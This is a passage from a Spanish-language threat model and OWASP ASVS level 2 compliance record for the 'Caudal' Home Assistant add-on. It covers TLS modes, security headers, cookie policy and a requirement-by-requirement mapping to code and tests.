por selectores CSS). Los estilos que Chart.js y Alpine aplican por CSSOM (`element.style`) no
los bloquea `style-src`; las hojas propias llevan el nonce en `<link rel="stylesheet">`. Se usa
la misma política en los dos modos para no mantener dos variantes.

No se emiten en Ingress: `Strict-Transport-Security`, `Clear-Site-Data`,
`Cross-Origin-Opener-Policy` (afectarían a todo el origen de HA o no aplican a un iframe) ni
`upgrade-insecure-requests` (HA puede servirse por HTTP en la LAN).

En Ingress, Caudal **no necesita certificados**: el navegador habla con HA (por HTTPS si el acceso
es remoto mediante Nabu Casa o el TLS de HA, o por HTTP en la LAN si así está configurado HA) y el
add-on solo recibe tráfico del proxy Ingress por la red interna de Supervisor (R-09). El add-on no
ofrece opciones `ssl`/`certfile`.

**Modo independiente** (D-06 resuelta; modos de SPEC §9.2, variable `CAUDAL_TLS`). El TLS propio
es opcional, pero **no hay modo HTTP para la red local** (D-14 resuelta: no existe ni como
opción). El arranque registra el modo en el log (sin datos):

| `CAUDAL_TLS` | Esquema creído | Cookies (§6.3) | HSTS | `upgrade-insecure-requests` | Amenazas propias |
| --- | --- | --- | --- | --- | --- |
| `off` (por defecto) | `http`; `allowed_hosts` fijado a `localhost`, `127.0.0.1`, `[::1]` (otro `Host` → 400) | `__Host-caudal_session`, `Secure` (los navegadores tratan `http://localhost` como contexto seguro: **[V]** en Safari) | No | No | TLS-S1 |
| `proxy` (recomendado en red) | `https` solo si la conexión viene de `CAUDAL_TRUSTED_PROXIES` **y** trae `X-Forwarded-Proto: https`; si no, 400 | `__Host-caudal_session`, `Secure` | Sí, también la emite Caudal (más restrictivo que SPEC §9.2, que la deja al proxy; un duplicado es inocuo) | Sí | TLS-S2 |
| `cert` | `https` (TLS directo, 1.2/1.3, suites Mozilla «intermediate»); certificado y clave en `/data/tls/cert.pem` y `key.pem` (`0600`); no arranca si faltan o no son válidos | `__Host-caudal_session`, `Secure` | Sí | Sí | TLS-I1 |
| `self-signed` | Como `cert`, con certificado ECDSA P-256 generado al primer arranque y su huella SHA-256 en el log | `__Host-caudal_session`, `Secure` | Sí | Sí | TLS-I1, TLS-S3 |

| Id | Amenaza | P/I | Medida | Verificación | Fase |
| --- | --- | --- | --- | --- | --- |
| TLS-S1 | `off` expuesto a la LAN por un mapeo de puertos incorrecto (`-p 8080:8080` en lugar de `127.0.0.1:8080:8080`). Un atacante de la LAN puede enviar `Host: localhost` y pasar `TrustedHostMiddleware`, y dentro de Docker la IP de par no distingue de forma fiable el tráfico local del de la LAN | M/A | `docker-compose` de ejemplo con `127.0.0.1:` explícito; documentación; aviso en el log en cada arranque con `off` («solo debe ser accesible desde este equipo»); `/setup` sigue exigiendo el token de un solo uso (AUT-S2) y el inicio de sesión mantiene argon2id y retardos (AUT-S1). Un navegador legítimo de la LAN no puede iniciar sesión (el `Host` no es de loopback), así que la exposición se nota enseguida. Riesgo residual R-13 | manual; revisión del compose | 5 |
| TLS-S2 | `X-Forwarded-Proto`/`X-Forwarded-For` falsificados por un cliente que no es el proxy | M/A | Solo se leen si la IP de par está en `CAUDAL_TRUSTED_PROXIES` (lista de IP exactas, sin comodines ni `*`); `proxy` sin esa lista no arranca; una petición directa que no viene del proxy → 400 | test | 5 |
| TLS-I1 | Robo de la clave privada del certificado | B/M | `/data/tls/` `0700`, ficheros `0600`, propiedad del UID 10001; nunca en logs, exportaciones ni respuestas; la clave no sale del proceso de uvicorn | test de permisos | 5 |
| TLS-S3 | Primer uso de `self-signed`: el usuario acepta el aviso del navegador sin comprobar y un atacante de la LAN se interpone | B/M | Huella SHA-256 en el log y en la documentación paso a paso para compararla; validez de 397 días; regeneración solo borrando el fichero | manual | 5 |

Cabeceras del modo independiente (iguales en los cuatro modos salvo lo que indica la tabla):

```
Content-Security-Policy: default-src 'none'; script-src 'nonce-{nonce}'; style-src 'nonce-{nonce}'; img-src 'self'; font-src 'self'; connect-src 'self'; form-action 'self'; frame-ancestors 'none'; frame-src 'none'; worker-src 'none'; manifest-src 'self'; object-src 'none'; base-uri 'none'[; upgrade-insecure-requests]
X-Frame-Options: DENY
Cross-Origin-Opener-Policy: same-origin
[Strict-Transport-Security: max-age=31536000]
```

- `Strict-Transport-Security` en `proxy`, `cert` y `self-signed`, solo si la petición es HTTPS;
  sin `includeSubDomains` por defecto para no afectar a otros servicios del usuario.
- Al cerrar sesión: `Clear-Site-Data: "cache", "cookies", "storage"`.

Compatibilidad necesaria en el frontend (requisito para el agente `frontend-ha`):

- Alpine.js **build CSP** (`@alpinejs/csp`), sin `x-html`.
- HTMX configurado con `<meta name="htmx-config" content='{"allowEval":false,"allowScriptTags":false,"includeIndicatorStyles":false,"selfRequestsOnly":true,"historyCacheSize":0}'>`;
  `historyCacheSize: 0` evita guardar HTML con datos en `localStorage`. Los indicadores se
  definen en la hoja de estilos propia.
- Chart.js: los datos se cargan por `fetch` a un endpoint JSON o desde
  `<script type="application/json" id="…">` (no ejecutable, generado con `tojson`); Chart.js
  modifica estilos por CSSOM, que la CSP no bloquea.
- Ningún atributo `style="…"` en plantillas ni en fragmentos HTMX.
- Se valora `require-trusted-types-for 'script'` en la fase 6 (HTMX usa `innerHTML`; requiere
  política de Trusted Types y pruebas).

### 6.3 Cookies

- Modo independiente (todos los modos de `CAUDAL_TLS`): `__Host-caudal_session=<token>; Path=/; Secure; HttpOnly; SameSite=Strict`
  (sin `Max-Age`: cookie de sesión del navegador; la caducidad real se aplica en servidor).
  No hay otras cookies. El token CSRF no va en cookie.
- No hay variante sin `Secure`: no existe modo HTTP para la LAN (D-14).
- Modo Ingress: Caudal **no fija cookies**. La identidad llega en las cabeceras de Ingress y el
  token CSRF se firma con la identidad del usuario de HA. Motivo: una cookie de Caudal viviría en
  el origen de HA y `Secure` fallaría si HA se sirve por HTTP.

## 7. OWASP ASVS 4.0.3, nivel 2

Estado de los requisitos aplicables a 2026-12-21 (cierre de la fase 6, criterio 2): ningún requisito queda **pendiente**; los que dependían de la publicación (1.14.2 y 10.3.1) se cumplen con la 1.0.0, la primera versión publicada. Columna "Fase": fase en la que
se verifica. Se incluyen los requisitos de nivel 1 y 2; los exclusivos de nivel 3 no se listan.
Los niveles de 3.2.4 y 7.3.3 y la lista de requisitos eliminados se han comprobado contra el
texto oficial de ASVS 4.0.3 (`OWASP/ASVS`, etiqueta `v4.0.3`: `4.0/en/0x12-V3-Session-management.md`, `4.0/en/0x15-V7-Error-Logging.md` y el CSV `4.0.3-en`), contrastado por el agente `revisor` el 2026-12-19.

Modo: **I** = Ingress, **S** = independiente, **ambos** si no se indica.

Estados de las filas de la fase 5 revisados el 2026-12-21 (agente `seguridad`, revisor I7) sobre
`fe100d9`: **cumplido** solo con código y un test que lo cubre (se citan ambos); **pendiente
(fase 6: motivo)** si falta el código, el test o la documentación (hoy ninguno); **manual** si solo se puede
comprobar en HA OS (`docs/addon-checklist.es.md`); **desviación aceptada** según §7.1.

### V1 Arquitectura, diseño y modelado de amenazas

| Req. | Aplica | Medida / motivo | Fase | Estado |
| --- | --- | --- | --- | --- |
| 1.1.1 | Sí | Ciclo de desarrollo seguro: CLAUDE.md, agente `seguridad`, revisión por fase | 0 | cumplido (documento: `CLAUDE.md` §Flujo de trabajo y §Seguridad, agentes `seguridad` y `revisor` en `.claude/agents/`, revisión por fase en §10 de este documento y `CHANGELOG.md`) |
| 1.1.2 | Sí | Este documento; revisión por fase | 0 | cumplido (documento: este modelo de amenazas, revisado en cada fase; historial en §10) |
| 1.1.3 | Sí | Criterios de aceptación de seguridad en SPEC por historia/pantalla | 0 | cumplido (documento: criterios de aceptación de seguridad por fase en `docs/SPEC.md` §13 y por historia en `docs/SPEC.md` §9) |
| 1.1.4 | Sí | Límites de confianza en §3 | 0 | cumplido (documento: límites de confianza en §3) |
| 1.1.5 | Sí | Arquitectura en SPEC + §3 | 0 | cumplido (documento: arquitectura en `docs/SPEC.md` y §3) |
| 1.1.6 | Sí | Controles centralizados: un middleware de modo/autenticación, uno de cabeceras, un cliente HTTP, un validador de ficheros | 1 | cumplido (un middleware de modo/identidad y cabeceras `app/api/edge.py`, `app/api/security.py`; registro único de rutas `app/api/routing.py`, `tests/api/test_matrix.py::test_every_registered_route_declares_its_level`; un único cliente HTTP `app/prices/http.py`, semgrep `caudal.http-only-in-prices`, `tests/semgrep/test_rules.py`; un único lector de ficheros en proceso aislado `app/imports/sandbox.py`, `tests/imports/test_sandbox.py`) |
| 1.1.7 | Sí | Lista de comprobación de código seguro: CLAUDE.md §Seguridad + reglas semgrep propias | 0 | cumplido (documento y reglas: `CLAUDE.md` §Seguridad y reglas propias `.semgrep/caudal.yml` con `tests/semgrep/test_rules.py::test_rule_fixtures` y `::test_app_is_clean`; se ejecutan en el CI) |
| 1.2.1 | Sí | Proceso de la app sin root, UID dedicado | 5 | cumplido (fase 5: `USER 10001` en la imagen independiente y bajada a 10001 en el add-on con `docker/drop.sh`; `tests/packaging/test_container.py`; trabajo `container` del CI comprueba `id -u` = 10001) |
| 1.2.2 | Sí | App ↔ Ingress (IP), App ↔ MQTT (credenciales de Supervisor), sin acceso a la API de Core (D-15 a); App ↔ proveedores con clave de API del usuario (PRE-I2); SQLite local sin red | 5 | cumplido (fase 5: puerta Ingress por par TCP en `app/api/edge.py`, `tests/api/test_ingress.py`; MQTT con credenciales de Supervisor, `tests/mqtt/test_service.py::test_supervisor_query_is_the_exact_literal_request`; `homeassistant_api: false`, `tests/packaging/test_addon.py`) |
| 1.2.3 | Sí | Un único mecanismo por modo (Ingress o sesión local) | 5 | cumplido (fase 5: un modo por arranque, `app/auth/modes.py`; `tests/auth/test_units.py::test_mode_detection_needs_both_the_token_and_the_options`, `tests/api/test_ingress.py::test_standalone_only_routes_do_not_exist_in_ingress`) |
| 1.2.4 | Sí | No hay vías alternativas (API sin autenticar, tokens estáticos) | 5 | cumplido (fase 5: registro único `app/api/routing.py` sin nivel por defecto; `tests/api/test_matrix.py::test_every_registered_route_declares_its_level`; semgrep `caudal.require-level`) |
| 1.4.1 | Sí | Control de acceso en servidor (dependencias FastAPI) | 5 | cumplido (fase 5: `require_level` en `app/api/deps.py`; `tests/api/test_matrix.py::test_route_levels`) |
| 1.4.4 | Sí | Mecanismo único de autorización por rol | 5 | cumplido (fase 5: `app/api/access.py` y `app/api/deps.py` para los dos modos; matriz ruta × 4 identidades × 2 modos en `tests/api/test_matrix.py`) |
| 1.4.5 | Sí | Autorización por función/rol, no por ruta de URL | 5 | cumplido (fase 5: nivel declarado en cada ruta de `app/api/routing.py`, no por prefijo de URL; `tests/api/test_matrix.py::test_route_levels`) |
| 1.5.1 | Sí | Requisitos de entrada/salida documentados (§4.1, §4.2, IMPORT_PROFILES) | 0 | cumplido (documento: entradas y salidas en §4.1 y §4.2, esquema de perfiles en `docs/IMPORT_PROFILES.md`) |
| 1.5.2 | Sí | Sin serialización binaria de objetos; YAML/JSON con esquema | 3 | cumplido (fase 3: YAML con cargador propio sobre `SafeLoader`, resultado del lector en JSON sin `pickle`) |
| 1.5.3 | Sí | Validación en servidor | 3 | cumplido (validación en el servidor con pydantic `extra="forbid"` en todo cuerpo, `app/api/body.py`; `tests/api/test_asvs_close.py::test_every_request_body_model_forbids_unknown_fields` y `::test_unknown_and_malformed_fields_are_refused_by_the_server`) |
| 1.5.4 | Sí | Codificación de salida en la plantilla / exportador | 5 | cumplido (fase 5: autoescape en `app/api/render.py`, guarda de fórmulas en la exportación; `tests/web/test_imports_pages.py::test_preview_texts_from_the_file_are_escaped`, `tests/api/test_flows.py::test_export_is_complete_safe_and_audited`) |
| 1.6.1 | Sí | Política de claves: `secret.key` generado, rotación documentada | 5 | cumplido (fase 5: `secret.key` y `pepper.key` generados en el primer arranque con `0600`, `app/db/datadir.py`, SPEC §4.2 y n.º 22; `tests/db/test_datadir.py`) |
| 1.6.2 | Sí | `secret.key` solo la usa el módulo de sesiones/CSRF; las claves de API de proveedores solo las lee `GuardedHttpClient` (D-16) | 5 | cumplido (fase 5: `secret.key` solo para CSRF y `pepper.key` solo para el hasher, `app/api/services.py`; `tests/auth/test_units.py::test_csrf_tokens`, `::test_hasher_is_peppered_argon2id_and_constant_shape`) |
| 1.6.3 | Sí | Rotación de `secret.key` (invalida sesiones) | 5 | cumplido (fase 6: rotación de `secret.key` documentada en `docs/OPERATIONS.md` §1 (borrar y reiniciar invalida los tokens CSRF; las sesiones están en la base de datos y no dependen de la clave: para cerrarlas todas, `python -m app.cli revoke-sessions`) y `pepper.key` no rotable (decisión SPEC n.º 22); `tests/api/test_asvs_close.py::test_rotating_secret_key_invalidates_csrf_tokens_but_not_stored_sessions`, `::test_restart_with_a_new_secret_key_keeps_sessions_and_needs_a_new_csrf_token` y `::test_cli_revoke_sessions_closes_every_session`) |
| 1.6.4 | Sí | Ningún secreto en el cliente | 5 | cumplido (fase 5: el cliente solo recibe tokens CSRF ligados a la identidad; las claves de API se muestran como «configurada», `tests/api/test_flows.py::test_settings_and_providers`; JS sin `document.cookie` ni almacenamiento, `tests/web/test_assets.py`) |
| 1.7.1 | Sí | Formato de log estructurado común | 1 | cumplido (fase 1: `app/logging.py`) |
| 1.7.2 | No | Sin sistema de logs remoto: logs a stdout del contenedor (HA/Docker). Riesgo aceptado | — | n/a |
| 1.8.1 | Sí | Clasificación de datos: §1 | 0 | cumplido (documento: clasificación de datos en §1) |
| 1.8.2 | Sí | Requisitos por nivel de protección: §4.11 y §6 | 0 | cumplido (documento: requisitos por nivel de protección en §4.11 y §6) |
| 1.9.1 | Parcial | I: TLS navegador–HA lo gestiona HA (Nabu Casa o TLS de HA); Ingress→app en red de Supervisor sin TLS (aceptado, R-09). S: `proxy`, `cert` o `self-signed`; `off` solo en loopback (§6.2) | 5 | cumplido (fase 5: S con `CAUDAL_TLS` `proxy`/`cert`/`self-signed` y `off` solo en loopback, `app/auth/tls.py`, `tests/api/test_tls.py`; I: TLS de HA, R-09) |
| 1.9.2 | Parcial | Verificación de certificados en salidas a proveedores | 2 | cumplido (el transporte por defecto verifica certificado y nombre con la raíz de `certifi`, `app/prices/http.py::default_transport`; `tests/prices/test_tls_egress.py::test_the_default_transport_refuses_an_untrusted_certificate` y `::test_the_default_transport_checks_the_host_name`; `app/mqtt/paho_transport.py` para el broker) |
| 1.10.1 | Sí | Git, PR obligatorio, commits convencionales, protección de rama | 0 | manual (git con PR obligatorio y commits convencionales, `CODEOWNERS`, plantilla de PR; protección de `main` y de las etiquetas con reglas de GitHub, `docs/RELEASE.md`) |
| 1.11.1 | Sí | Funciones de negocio documentadas en SPEC | 0 | cumplido (documento: funciones de negocio en `docs/SPEC.md`) |
| 1.11.2 | Sí | Importación y recálculo sin estado compartido no sincronizado (una importación a la vez, transacciones) | 3 | cumplido (fase 3: `flock` de un lector por instalación; confirmación en una transacción) |
| 1.12.2 | Sí | Los ficheros subidos nunca se sirven de vuelta | 3 | cumplido (los ficheros subidos se borran tras la vista previa y no existe ruta que los devuelva; el servidor de estáticos solo sirve `app/web/static` con una lista de extensiones, `app/api/routes/system.py`; `tests/api/test_asvs_close.py::test_files_in_data_are_never_served_by_the_static_route`, `tests/imports/test_tmpfiles.py::test_scoped_deletes_on_success_and_on_error`) |
| 1.14.1 | Sí | Separación: proceso lector aislado; contenedor | 3/5 | cumplido (fase 3/5: lectores en `ReaderSandbox`, que `app/api/services.py` instancia por defecto y usan los tests de subida de `tests/api/test_demo.py`; contenedor sin root, de solo lectura y sin capacidades en el trabajo `container` del CI. Residual R-10: el lector conserva `/data` y red) |
| 1.14.2 | Sí | Imágenes firmadas, despliegue verificado | 6 | cumplido desde la 1.0.0 (pipeline en `.github/workflows/release.yml`: construcción multiarquitectura por digest, Trivy, etiquetado como último paso, SBOM; la firma `cosign` keyless, la atestación del SBOM y la de procedencia de GitHub solo se ejecutan con `if: !github.event.repository.private`, porque escriben la identidad del repositorio en el registro público Rekor; test `tests/packaging/test_release_workflow.py::test_release_signs_attests_and_never_publishes`) |
| 1.14.3 | Sí | Renovate, pip-audit y Trivy avisan de componentes obsoletos | 1 | cumplido (`.github/dependabot.yml` semanal agrupado para acciones, Docker, uv y herramientas de CI, sin servicio externo; pip-audit y Trivy de imagen y configuración en `ci.yml`; `.github/workflows/nightly.yml` repite pip-audit y Trivy de imágenes reconstruidas sin caché cada noche; test `tests/packaging/test_supply_chain.py`; limitación: Dependabot no lee las bases declaradas con `ARG`, las cubre el Trivy nocturno) |
| 1.14.4 | Sí | Construcción reproducible de la imagen en CI | 5 | cumplido (fase 5: el CI construye las dos imágenes desde bases fijadas por digest y `uv sync --locked`, y verifica arranque de solo lectura, UID 10001, sin capacidades y salud; `tests/packaging/test_container.py`) |
| 1.14.5 | Sí | Contenedor y lectores en proceso aislado | 5 | cumplido (fase 5: ver 1.14.1; compose con `read_only`, `cap_drop: ALL`, `no-new-privileges`, `tests/packaging/test_container.py::test_compose_example_is_hardened`) |
| 1.14.6 | Sí | Sin tecnologías cliente obsoletas (Flash, applets) | 5 | cumplido (fase 5: solo HTML, JS propio y vendorizado; CSP `object-src 'none'`; `tests/api/test_security.py::check_headers`, `tests/web/test_assets.py`) |

### V2 Autenticación

En modo Ingress la autenticación la hace HA; los requisitos se aplican al modo independiente (S).

| Req. | Aplica | Medida / motivo | Fase | Estado |
| --- | --- | --- | --- | --- |
| 2.1.1 | S | Mínimo 12 caracteres | 5 | cumplido (fase 5: `app/auth/passwords.py::check_policy`; `tests/auth/test_units.py::test_password_policy`, `tests/api/test_standalone.py::test_setup_only_with_the_one_time_token`) |
| 2.1.2 | S | Hasta 128 caracteres | 5 | cumplido (fase 5: 128 caracteres aceptados, 129+ rechazados; `tests/auth/test_units.py::test_password_policy`) |
| 2.1.3 | S | Sin truncado | 5 | cumplido (fase 5: HMAC-SHA256 sobre la contraseña completa antes de argon2, sin recorte, `Argon2PasswordHasher._prepare`; `tests/auth/test_units.py::test_password_policy` acepta 128 caracteres) |
| 2.1.4 | S | Unicode permitido | 5 | cumplido (fase 5: Unicode con NFKC para medir; `tests/auth/test_units.py::test_password_policy`) |
| 2.1.5 | S | Cambio de contraseña | 5 | cumplido (fase 5: `POST /me/password`; `tests/api/test_standalone.py::test_password_change_closes_the_other_sessions`) |
| 2.1.6 | S | Cambio exige actual y nueva | 5 | cumplido (fase 5: actual errónea → 403; `tests/api/test_standalone.py::test_new_user_must_change_the_initial_password`) |
| 2.1.7 | S | Lista local de contraseñas comprometidas (sin API externa) | 5 | cumplido (fase 5: lista local y reglas de previsibilidad, sin consulta externa, alcance según DECISIONS (F5-B5); `tests/api/test_review5_auth.py::test_predictable_passwords_are_refused`, `::test_passwords_close_to_the_username_are_refused`) |
| 2.1.8 | S | Indicador de fortaleza | 5 | cumplido (fase 5: `app/web/static/js/auth.js`; `tests/web/test_auth_pages.py`, `tests/e2e/test_flows.py`) |
| 2.1.9 | S | Sin reglas de composición | 5 | cumplido (fase 5: sin reglas de composición; `tests/auth/test_units.py::test_password_policy`) |
| 2.1.10 | S | Sin rotación periódica | 5 | cumplido (fase 5: sin caducidad de contraseñas; solo caduca la contraseña inicial, `app/auth/users.py`) |
| 2.1.11 | S | Pegado permitido | 5 | cumplido (fase 5: campos `type=password` sin bloqueo de pegado; `tests/web/test_assets.py` y `tests/web/test_data_templates_hygiene_pages.py` prohíben manejadores en línea) |
| 2.1.12 | S | Mostrar contraseña | 5 | cumplido (fase 6: casilla «Mostrar la contraseña» nativa, creada por `app/web/static/js/auth.js` bajo cada campo de contraseña salvo el token de instalación; `aria-controls`, se deshace al enviar y al ocultar la página; sin script en línea; `tests/api/test_asvs_close.py::test_show_password_control_is_own_csp_safe_script`) |
| 2.2.1 | S | Retardo exponencial (AUT-S1) | 5 | cumplido (fase 5: AUT-S1; `tests/api/test_standalone.py::test_exponential_delay_never_a_permanent_lock`, `tests/api/test_review5_auth.py` (reserva atómica, semáforo, tablas por cuenta+IP y por IP, cuentas inexistentes) y el retardo persistente por cuenta en `app/auth/throttle.py` (`account_delay`, `_account_wait`, `record_failure`) con `tests/api/test_login_account_delay.py`. Abierto F5d-B1 (§8.6): tras 24 h, un reinicio o el desalojo de la tabla en memoria, una cuenta existente responde distinto de una inexistente) |
| 2.2.2 | No | Sin autenticadores débiles (SMS/correo) | — | n/a |
| 2.2.3 | Parcial | Sin correo: aviso dentro de la app en el siguiente inicio de sesión tras cambios de credenciales y recuento de intentos fallidos desde el último acceso (compensación de D-02) | 5 | cumplido (fase 6: recuento de intentos fallidos en la primera página, `tests/api/test_review5_auth.py::test_previous_failed_logins_reaches_the_first_page_once`, `tests/e2e/test_flows.py`; aviso del cambio o restablecimiento de contraseña en la primera página del siguiente inicio de sesión, guardado por usuario (`setting` `credential_notices.<id>`: tipo y hora) y borrado al mostrarse, `app/auth/notices.py`; `tests/api/test_asvs_close.py::test_password_change_is_announced_once_at_the_next_sign_in`, `::test_reset_is_announced_after_the_forced_change_flow` y `::test_notices_are_per_user_and_hold_no_secret`) |
| 2.3.1 | S | Contraseña inicial al crear usuario: aleatoria, `app_user.must_change_password = 1`, caduca | 5 | cumplido (fase 5: `secrets.token_urlsafe(12)`, `must_change_password` y caducidad de 72 h comprobada al iniciar sesión (`app/auth/users.py:171`); `tests/api/test_standalone.py::test_new_user_must_change_the_initial_password`, `tests/api/test_asvs_pass.py::test_initial_password_expires_after_72_hours`) |
| 2.3.2 | No | D-02 rechazada: sin autenticadores adicionales | — | n/a |
| 2.3.3 | No | Sin autenticadores con renovación | — | n/a |
| 2.4.1 | S | argon2id | 5 | cumplido (fase 5: argon2id `t=3, m=65536, p=4`; `tests/auth/test_units.py::test_hasher_is_peppered_argon2id_and_constant_shape`, `tests/api/test_standalone.py::test_password_hash_is_peppered_argon2id`) |
| 2.4.2 | S | Sal ≥ 128 bits (argon2-cffi por defecto) | 5 | cumplido (fase 5: sal de 16 bytes de `argon2-cffi` en formato PHC; `tests/api/test_standalone.py::test_password_hash_is_peppered_argon2id`) |
| 2.4.3 | No | No se usa PBKDF2 | — | n/a |
| 2.4.4 | No | No se usa bcrypt | — | n/a |
| 2.4.5 | S | Pepper: HMAC con `secret.key` antes de argon2 (**decisión menor**, recomendado) | 5 | cumplido (fase 5: `pepper.key` propio; `tests/auth/test_units.py::test_hasher_is_peppered_argon2id_and_constant_shape` (otra pimienta no verifica), `tests/api/test_standalone.py::test_password_hash_is_peppered_argon2id`) |
| 2.5.1 | No | Sin secretos de activación/recuperación enviados (sin correo) | — | n/a |
| 2.5.2 | S | Sin pistas ni preguntas secretas | 5 | cumplido (fase 5: no existen pistas ni preguntas secretas en `app/web/templates/auth/`) |
| 2.5.3 | S | Recuperación por otro administrador (restablece, nunca revela) o por CLI dentro del contenedor | 5 | cumplido (el administrador restablece con una contraseña inicial nueva, nunca ve la actual, `tests/api/test_standalone.py::test_user_administration_rules`; y por CLI dentro del contenedor, `python -m app.cli reset-password <usuario>` (`app/cli.py`, SPEC n.º 22, `docs/OPERATIONS.md` §2): contraseña aleatoria mostrada una vez, cambio obligatorio, sesiones cerradas y fila `password.reset` de `audit_log` con actor `system`; `tests/api/test_asvs_close.py::test_cli_reset_password_prints_a_random_password_audits_and_forces_a_change`) |
| 2.5.4 | S | Sin cuentas por defecto (`admin`/`admin`) | 5 | cumplido (fase 5: sin cuentas por defecto, `/setup` con token; `tests/api/test_standalone.py::test_setup_only_with_the_one_time_token`) |
| 2.5.5 | Parcial | Aviso en la app (ver 2.2.3) | 5 | cumplido (fase 6: ver 2.2.3; el usuario ve el aviso de cambio o restablecimiento de contraseña, también un invitado, `tests/api/test_asvs_close.py::test_the_notice_is_not_shown_in_the_session_that_made_the_change`) |
| 2.5.6 | S | Restablecimiento por administrador o CLI con acceso al contenedor | 5 | cumplido (restablecimiento por administrador con contraseña inicial de un uso, cambio obligatorio y cierre de sesiones, `tests/api/test_standalone.py::test_user_administration_rules`; y por CLI para un administrador único que olvide la contraseña, `tests/api/test_asvs_close.py::test_cli_reset_password_prints_a_random_password_audits_and_forces_a_change` y `::test_cli_without_a_data_directory_does_nothing`; solo con acceso directo al contenedor) |
| 2.5.7 | No | D-02 rechazada: sin OTP ni MFA | — | n/a |
| 2.6.x | No | Sin secretos de consulta (códigos de recuperación) | — | n/a |
| 2.7.x | No | Sin autenticadores fuera de banda | — | n/a |
| 2.8.x | No | D-02 rechazada: sin TOTP | — | n/a |
| 2.9.x | No | Sin verificadores criptográficos (WebAuthn) en 1.0 | — | n/a |
| 2.10.1 | Sí | MQTT con credenciales de Supervisor, no fijas en código | 5 | cumplido (fase 5: `app/mqtt/supervisor.py`; `tests/mqtt/test_service.py::test_supervisor_query_is_the_exact_literal_request`) |
| 2.10.2 | Sí | Sin credenciales por defecto entre servicios | 5 | cumplido (fase 5: sin credenciales MQTT en código ni opciones, `tests/packaging/test_addon.py::test_options_and_schema`; sin cuentas de aplicación por defecto, 2.5.4) |
| 2.10.3 | Sí | Credenciales MQTT solo en memoria | 5 | cumplido (fase 5: `tests/mqtt/test_service.py::test_credentials_are_not_in_repr_and_not_written`) |
| 2.10.4 | Sí | Ningún secreto en código (gitleaks) | 0 | cumplido (gitleaks sobre todo el historial en el CI, trabajo `gitleaks` de `.github/workflows/ci.yml` con `.gitleaks.toml`; regla de `CLAUDE.md` de ejecutar `gitleaks protect --staged` antes de cada commit; secretos solo en `/data` con `0600`, `tests/db/test_datadir.py`) |

### V3 Gestión de sesiones

| Req. | Aplica | Medida / motivo | Fase | Estado |
| --- | --- | --- | --- | --- |
| 3.1.1 | Ambos | Ningún token en URL (el token de Ingress en la ruta es de HA, no de sesión de Caudal) | 5 | cumplido (fase 5: sesión solo en cookie; CSRF en cabecera o cuerpo; token de `/setup` en el cuerpo; `tests/api/test_standalone.py::test_setup_only_with_the_one_time_token`, `tests/api/test_security.py::test_form_field_token_is_accepted`) |
| 3.2.1 | S | Token nuevo al autenticar | 5 | cumplido (fase 5: `tests/api/test_standalone.py::test_login_regenerates_the_session_token`, `::test_reauthentication_is_required_for_a_plus_r_routes` (rotación al reautenticar)) |
| 3.2.2 | S | 256 bits | 5 | cumplido (fase 5: `secrets.token_urlsafe(32)`, solo SHA-256 en BD, `app/auth/sessions.py`; `tests/api/test_standalone.py::test_login_regenerates_the_session_token`) |
| 3.2.3 | S | Solo cookie `HttpOnly`; nada en `localStorage` | 5 | cumplido (fase 5: `tests/api/test_standalone.py::test_setup_only_with_the_one_time_token` (`HttpOnly`), `tests/web/test_assets.py::test_own_scripts_have_no_dangerous_apis` (sin `localStorage`)) |
| 3.2.4 | S | Nivel 2 y 3. Tokens generados con `secrets` (CSPRNG del sistema operativo) | 5 | cumplido (fase 5: `secrets` en `app/auth/sessions.py`, `app/auth/setup.py` y `app/auth/users.py`; mismo test que 3.2.2) |
| 3.3.1 | S | Cierre de sesión invalida en servidor | 5 | cumplido (fase 5: `tests/api/test_standalone.py::test_logout_clears_the_session_and_the_site_data`) |
| 3.3.2 | S | Inactividad 30 min, absoluta 12 h | 5 | cumplido (fase 5: `tests/api/test_standalone.py::test_idle_and_absolute_expiry`) |
| 3.3.3 | S | Cerrar las demás sesiones tras cambiar contraseña | 5 | cumplido (fase 5: `tests/api/test_standalone.py::test_password_change_closes_the_other_sessions`) |
| 3.3.4 | S | Pantalla de sesiones activas | 5 | cumplido (fase 5: `/me/sessions`; `tests/api/test_standalone.py::test_sessions_list_and_revoke`, `tests/web/test_auth_pages.py::test_password_and_sessions_pages`) |
| 3.4.1 | S | `Secure` en todos los modos (en `off`, gracias al contexto seguro de loopback) | 5 | cumplido (fase 5: `tests/api/test_standalone.py::test_setup_only_with_the_one_time_token`) |
| 3.4.2 | S | `HttpOnly` | 5 | cumplido (fase 5: mismo test que 3.4.1) |
| 3.4.3 | S | `SameSite=Strict` | 5 | cumplido (fase 5: mismo test que 3.4.1) |
| 3.4.4 | S | Prefijo `__Host-` | 5 | cumplido (fase 5: mismo test que 3.4.1) |
| 3.4.5 | S | `Path=/` (requerido por `__Host-`); si se sirve bajo subruta compartida, documentar | 5 | cumplido (fase 5: `Path=/` sin `Domain`; mismo test que 3.4.1) |
| 3.5.1 | No | Sin OAuth | — | n/a |
| 3.5.2 | S | Sesiones, no secretos estáticos de API | 5 | cumplido (fase 5: sin tokens estáticos de API; toda ruta no pública exige sesión o Ingress, `tests/api/test_matrix.py::test_route_levels`) |
| 3.5.3 | No | Sin tokens sin estado (JWT); el token CSRF firmado no es de sesión | — | n/a |
| 3.7.1 | S | Reautenticación para operaciones sensibles (AUT-E2) | 5 | cumplido (fase 5: `tests/api/test_standalone.py::test_reauthentication_is_required_for_a_plus_r_routes`; en I, confirmación escrita, `tests/api/test_ingress.py::test_typed_confirmation_is_required_in_ingress`) |

### V4 Control de acceso

| Req. | Aplica | Medida / motivo | Fase | Estado |
| --- | --- | --- | --- | --- |
| 4.1.1 | Sí | En servidor | 5 | cumplido (fase 5: `app/api/deps.py`; `tests/api/test_matrix.py::test_route_levels`) |
| 4.1.2 | Sí | Rol y usuario solo desde la sesión o las cabeceras Ingress validadas | 5 | cumplido (fase 5: identidad desde la BD por sesión o `X-Remote-User-Id` validado tras ING-S1; `tests/api/test_ingress.py::test_direct_access_is_refused_even_with_forged_headers`, `tests/api/test_review5_edge.py::test_repeated_identity_headers_are_refused`; semgrep `caudal.identity-headers-only-at-edge`) |
| 4.1.3 | Sí | Mínimo privilegio: tres niveles `guest` (solo portada, sin datos), `viewer` (lectura) y `admin`, iguales en los dos modos; por defecto `guest` para usuarios de HA no administradores (ING-E1, WEB-E2, WEB-I4) | 5 | cumplido (fase 5: `tests/api/test_matrix.py::test_route_levels`, `tests/api/test_ingress.py::test_new_user_is_guest_and_sees_only_the_home`, `tests/api/test_demo.py::test_guest_never_sees_a_demo_value`) |
